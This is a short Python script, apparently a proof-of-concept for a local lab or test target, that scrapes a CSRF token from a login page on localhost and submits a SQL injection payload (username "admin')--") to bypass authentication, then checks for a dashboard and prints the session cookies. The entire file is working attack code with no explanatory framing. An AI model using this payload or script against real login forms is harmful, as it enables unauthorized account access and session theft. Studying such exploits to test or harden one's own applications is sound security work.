from bs4 import BeautifulSoup
import requests

BASE_URL = "http://localhost:5000"

with requests.Session() as session:
    response = session.get(BASE_URL)

    soup = BeautifulSoup(response.text, "html.parser")
    token_input = soup.find("input", {"name": "csrftoken"})
    csrf_token = token_input["value"] if token_input else None

    payload = {
        "username": "admin')--",
        "password": "anything",
        "csrftoken": csrf_token,
    }

    r = session.post(f"{BASE_URL}/login", data=payload)
    print("Status:", r.status_code)
    print("Logged in:", "Dashboard" in r.text)
    print("Cookies:", session.cookies.get_dict())
